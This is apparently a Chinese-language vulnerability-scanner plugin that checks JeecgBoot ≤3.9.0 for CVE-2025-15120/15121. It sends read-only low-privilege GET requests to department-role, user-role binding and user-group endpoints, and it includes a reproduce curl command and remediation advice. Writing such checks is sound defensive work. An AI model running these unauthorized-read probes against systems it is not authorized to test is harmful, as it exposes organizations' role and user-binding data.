# -*- coding: utf-8 -*-
"""CVE-2025-15120：JeecgBoot 部门角色列表越权读取

漏洞
====
JeecgBoot ≤3.9.0 的 `GET /sys/sysDepartRole/getDeptRoleList` 没有权限注解，
低权账号传入任意 `departId/userId` 即可读取该部门的角色目录与用户角色绑定；
同族还有 `/getDeptRoleByUserId`、`/queryById` 等未注解读取接口（CVE-2025-15119/15121）。

安全边界
========
只发 GET；不修改部门/角色；证据只记录条数和字段名，不展开角色名、不输出用户数据。
"""

from __future__ import annotations

import json

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from core.http import join_url
from core.lowpriv import resolve_surface_account
from lib.colors import no, ok
from lib.jeecg_auth import login_token
from lib.output import emit
from plugins.base import PluginBase

TREE_PATHS = ("/sys/sysDepart/queryTreeList",)
USER_PATH = "/sys/user/list"
ROLE_PATH = "/sys/sysDepartRole/getDeptRoleList"
BINDING_PATH = "/sys/sysDepartRole/getDeptRoleByUserId"
UGROUP_LIST = "/system/sysUgroupUser/list"
UGROUP_BY_ID = "/system/sysUgroupUser/queryById"
PREFIXES = ("/jeecg-boot", "")
DENIED_HINTS = ("没有权限", "未登录", "请登录", "unauthorized", "forbidden")
ROLE_KEYS = ("roleName", "roleCode", "droleId", "departId", "roleId")
BINDING_KEYS = ("userId", "droleId", "roleId", "departId")
UGROUP_KEYS = ("userId", "groupId", "tenantId", "id")


def _parse_json(text):
    try:
        return json.loads(text or "")
    except (ValueError, TypeError):
        return None


def _is_denied(resp) -> bool:
    if getattr(resp, "status_code", 0) in (401, 403):
        return True
    body = _parse_json(getattr(resp, "text", ""))
    if isinstance(body, dict) and body.get("code") in (401, 403, 510):
        return True
    text = (getattr(resp, "text", "") or "").lower()
    return any(h in text for h in DENIED_HINTS)


def _body(resp):
    if getattr(resp, "status_code", 0) != 200:
        return None
    body = _parse_json(getattr(resp, "text", ""))
    if not isinstance(body, dict):
        return None
    if body.get("code") not in (0, 200, None):
        return None
    return body


def _result(body):
    return body.get("result") if "result" in body else body.get("data")


def _first_id(body) -> str:
    data = _result(body)

    def walk(node):
        if isinstance(node, list):
            for item in node:
                found = walk(item)
                if found:
                    return found
        elif isinstance(node, dict):
            if node.get("id") not in (None, "", 0, "0"):
                return str(node["id"])
            for key in ("records", "list", "children"):
                found = walk(node.get(key))
                if found:
                    return found
        return ""

    return walk(data)


def _role_rows(body):
    data = _result(body)
    if isinstance(data, dict):
        for key in ("records", "list", "rows", "items"):
            if isinstance(data.get(key), list):
                data = data[key]
                break
        else:
            data = [data] if data else []
    if not isinstance(data, list):
        return []
    return [x for x in data if isinstance(x, dict) and any(k in x for k in ROLE_KEYS)]


def _binding_rows(body):
    data = _result(body)
    if isinstance(data, dict):
        for key in ("records", "list", "rows", "items"):
            if isinstance(data.get(key), list):
                data = data[key]
                break
        else:
            data = [data] if data else []
    if not isinstance(data, list):
        return []
    return [x for x in data if isinstance(x, dict) and any(k in x for k in BINDING_KEYS)]


def _ugroup_rows(body):
    data = _result(body)
    if isinstance(data, dict):
        for key in ("records", "list", "rows", "items"):
            if isinstance(data.get(key), list):
                data = data[key]
                break
    if not isinstance(data, list):
        return []
    return [x for x in data if isinstance(x, dict) and any(k in x for k in UGROUP_KEYS)]


class JeecgDepartRoleAuthzPlugin(PluginBase):
    name = "JeecgBoot 部门角色列表越权"
    cve = "CVE-2025-15120"
    cve_published = "2025-12-28"
    source = "NVD"
    severity = "low"
    category = "vuln"
    affected_versions = "<=3.9.0"
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A01:2021"
    vuln_type = "auth"
    description = (
        "JeecgBoot <=3.9.0 的 /sys/sysDepartRole/getDeptRoleList、getDeptRoleByUserId 缺少权限校验，"
        "低权账号可读取任意部门的角色目录、用户角色绑定与用户组成员关系（CVE-2025-15120/15121 与 sysUgroupUser 同族）"
    )
    fix = "升级 JeecgBoot 至 3.9.1+；为 sysDepartRole 只读接口补权限与部门归属校验"
    fix_detail = (
        "【升级方案】升级 JeecgBoot 至 3.9.1+（补权限注解）\n"
        "【代码修复】getDeptRoleList/getDeptRoleByUserId/queryById 增加权限与部门归属校验；\n"
        "  不信任客户端传入的 departId/userId\n"
        "【最小化】只返回必要字段，角色目录按需授权\n"
        "【合规】OWASP A01:2021 失效的访问控制；等保 2.0 8.1.3"
    )
    reproduce = (
        "# 低权账号读取部门角色（只读）：\n"
        'curl -i "http://target/jeecg-boot/sys/sysDepartRole/getDeptRoleList?departId=1&userId=1" \\\n'
        '  -H "X-Access-Token: <低权 token>"\n'
        "# 预期（漏洞版）：200 + result 列表含 roleName/roleCode\n"
        '# 预期（修复版）：200 + {"code":510,"message":"没有权限"} 或 401/403'
    )

    def verify(self, target, session):
        last_url = join_url(target, ROLE_PATH)
        account = resolve_surface_account(session)
        saw_wall = False

        # 1) 未登录直读（多数部署会 401，但网关差异需实测）
        for prefix in PREFIXES:
            resp = self._raw_get(session, target, f"{prefix}{ROLE_PATH}", {"departId": "1", "userId": "1"})
            if resp is None:
                continue
            if _is_denied(resp):
                saw_wall = True
                break
            body = _body(resp)
            if body is not None:
                hit = self._hit(join_url(target, f"{prefix}{ROLE_PATH}"), body)
                if hit:
                    emit(ok("存在 JeecgBoot 部门角色列表越权（未登录）"))
                    return hit

        if not saw_wall:
            emit(no("JeecgBoot 部门角色列表越权（未发现接口）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="未发现可识别的 getDeptRoleList 响应（可能已修复/路径不同），无法判定",
                unknown_reason=UnknownReason.ENDPOINT_ABSENT.value,
            )

        if not account:
            emit(no("JeecgBoot 部门角色列表越权（缺少低权账号）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="接口要求登录；未提供 --surface-account 低权账号，无法安全验证",
                unknown_reason=UnknownReason.NO_LOWPRIV.value,
            )

        token, login_url = login_token(session, target, account[0], account[1])
        if not token:
            emit(no("JeecgBoot 部门角色列表越权（低权登录失败）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="低权账号登录失败，无法验证",
                unknown_reason=UnknownReason.AUTH_WALL.value,
            )
        headers = {"X-Access-Token": token}

        # 2) 低权：先取部门/用户 id（只读），再读部门角色
        depart_id, user_id = self._harvest_ids(session, target, headers)

        denied = 0
        saw_business = False
        for prefix in PREFIXES:
            url = join_url(target, f"{prefix}{ROLE_PATH}")
            resp = self._raw_get(
                session, target, f"{prefix}{ROLE_PATH}", {"departId": depart_id, "userId": user_id}, headers
            )
            if resp is None:
                continue
            last_url = url
            if _is_denied(resp):
                denied += 1
                continue
            body = _body(resp)
            if body is None:
                continue
            saw_business = True
            hit = self._hit(url, body)
            if hit:
                emit(ok("存在 JeecgBoot 部门角色列表越权（低权账号）"))
                return hit
        # 同族：用户-部门角色绑定（CVE-2025-15121）
        for prefix in PREFIXES:
            url = join_url(target, f"{prefix}{BINDING_PATH}")
            resp = self._raw_get(
                session, target, f"{prefix}{BINDING_PATH}", {"userId": user_id, "departId": depart_id}, headers
            )
            if resp is None:
                continue
            last_url = url
            if _is_denied(resp):
                denied += 1
                continue
            body = _body(resp)
            if body is None:
                continue
            saw_business = True
            hit = self._binding_hit(url, body)
            if hit:
                emit(ok("存在 JeecgBoot 用户部门角色绑定越权（低权账号）"))
                return hit

        # 同族：用户组成员关系（/system/sysUgroupUser，公开 PoC JB-c081）
        ug_hit, ug_denied, ug_business, ug_url = self._probe_ugroup(session, target, headers)
        denied += ug_denied
        saw_business = saw_business or ug_business
        if ug_url:
            last_url = ug_url
        if ug_hit:
            emit(ok("存在 JeecgBoot 用户组成员关系越权（低权账号）"))
            return ug_hit

        if denied:
            emit(no("不存在 JeecgBoot 部门角色列表越权"))
            return ScanResult(
                kind="vuln",
                name=self.name,
                status=STATUS_SAFE,
                url=last_url,
                evidence="低权账号访问 getDeptRoleList 被拒绝（401/403 或 code 510）",
            )
        if saw_business:
            return ScanResult(
                kind="vuln",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="低权账号访问返回业务响应，但部门/用户无角色数据（或接口已修复），无法判定",
                unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
            )
        return ScanResult(
            kind="vuln",
            name=self.name,
            status=STATUS_UNKNOWN,
            url=last_url,
            evidence="低权账号访问未得到业务响应（网络/网关差异），无法判定",
            unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
        )

    @staticmethod
    def _raw_get(session, target, path, params, headers=None):
        try:
            return session.get(join_url(target, path), params=params, headers=headers or None)
        except Exception:
            return None

    @classmethod
    def _get_body(cls, session, target, path, params, headers=None):
        resp = cls._raw_get(session, target, path, params, headers)
        if resp is None or _is_denied(resp):
            return None
        return _body(resp)

    def _harvest_ids(self, session, target: str, headers: dict):
        """只读取部门 id 与用户 id；失败时回退到 1（仅公开 id，不遍历）。"""
        depart_id = ""
        for prefix in PREFIXES:
            body = self._get_body(session, target, f"{prefix}{TREE_PATHS[0]}", {}, headers)
            if body is not None:
                depart_id = _first_id(body)
                if depart_id:
                    break
        user_id = ""
        for prefix in PREFIXES:
            body = self._get_body(session, target, f"{prefix}{USER_PATH}", {"pageNo": "1", "pageSize": "1"}, headers)
            if body is not None:
                user_id = _first_id(body)
                if user_id:
                    break
        return depart_id or "1", user_id or "1"

    def _probe_ugroup(self, session, target: str, headers: dict):
        """探测 /system/sysUgroupUser/list 与 queryById。

        Returns:
            (hit, denied_count, saw_business, last_url)
        """
        denied = 0
        saw_business = False
        last_url = ""
        ugroup_id = ""
        for prefix in PREFIXES:
            url = join_url(target, f"{prefix}{UGROUP_LIST}")
            resp = self._raw_get(session, target, f"{prefix}{UGROUP_LIST}", {"pageNo": "1", "pageSize": "5"}, headers)
            if resp is None:
                continue
            last_url = url
            if _is_denied(resp):
                denied += 1
                continue
            body = _body(resp)
            if body is None:
                continue
            saw_business = True
            hit = self._ugroup_hit(url, body)
            if hit:
                return hit, denied, saw_business, last_url
            ugroup_id = _first_id(body)
        for prefix in PREFIXES:
            url = join_url(target, f"{prefix}{UGROUP_BY_ID}")
            target_id = ugroup_id or "1"
            resp = self._raw_get(session, target, f"{prefix}{UGROUP_BY_ID}", {"id": target_id}, headers)
            if resp is None:
                continue
            last_url = url
            if _is_denied(resp):
                denied += 1
                continue
            body = _body(resp)
            if body is None:
                continue
            saw_business = True
            hit = self._ugroup_by_id_hit(url, body)
            if hit:
                return hit, denied, saw_business, last_url
        return None, denied, saw_business, last_url

    def _ugroup_hit(self, url: str, body) -> ScanResult | None:
        rows = _ugroup_rows(body)
        if not rows:
            return None
        fields = sorted({key for row in rows for key in UGROUP_KEYS if row.get(key) not in (None, "", [], {})})
        return ScanResult(
            kind="vuln",
            name=self.name,
            severity=self.severity,
            status=STATUS_CONFIRMED,
            url=url,
            evidence=f"低权账号读取用户组成员关系 {len(rows)} 条（ID 未输出），字段：{'、'.join(fields)}",
            fix=self.fix,
            extra={
                "vuln_type": "auth",
                "plugin_name": "jeecg_depart_role_authz",
                "cve": self.cve,
                "count": len(rows),
                "fields": fields,
            },
        )

    def _ugroup_by_id_hit(self, url: str, body) -> ScanResult | None:
        data = _result(body)
        if not isinstance(data, dict):
            return None
        fields = sorted(key for key in UGROUP_KEYS if data.get(key) not in (None, "", [], {}))
        if not fields:
            return None
        return ScanResult(
            kind="vuln",
            name=self.name,
            severity=self.severity,
            status=STATUS_CONFIRMED,
            url=url,
            evidence=f"低权账号读取用户组成员记录，返回字段：{'、'.join(fields)}（值未输出）",
            fix=self.fix,
            extra={
                "vuln_type": "auth",
                "plugin_name": "jeecg_depart_role_authz",
                "cve": self.cve,
                "fields": fields,
            },
        )

    def _binding_hit(self, url: str, body) -> ScanResult | None:
        rows = _binding_rows(body)
        if not rows:
            return None
        fields = sorted({key for row in rows for key in BINDING_KEYS if row.get(key) not in (None, "", [], {})})
        return ScanResult(
            kind="vuln",
            name=self.name,
            severity=self.severity,
            status=STATUS_CONFIRMED,
            url=url,
            evidence=f"低权账号读取用户部门角色绑定 {len(rows)} 条（ID 未输出），字段：{'、'.join(fields)}",
            fix=self.fix,
            extra={
                "vuln_type": "auth",
                "plugin_name": "jeecg_depart_role_authz",
                "cve": "CVE-2025-15121",
                "count": len(rows),
                "fields": fields,
            },
        )

    def _hit(self, url: str, body) -> ScanResult | None:
        rows = _role_rows(body)
        if not rows:
            return None
        fields = sorted({key for row in rows for key in ROLE_KEYS if row.get(key) not in (None, "", [], {})})
        return ScanResult(
            kind="vuln",
            name=self.name,
            severity=self.severity,
            status=STATUS_CONFIRMED,
            url=url,
            evidence=f"低权账号读取部门角色 {len(rows)} 条（角色名未输出），字段：{'、'.join(fields)}",
            fix=self.fix,
            extra={
                "vuln_type": "auth",
                "plugin_name": "jeecg_depart_role_authz",
                "cve": self.cve,
                "count": len(rows),
                "fields": fields,
            },
        )
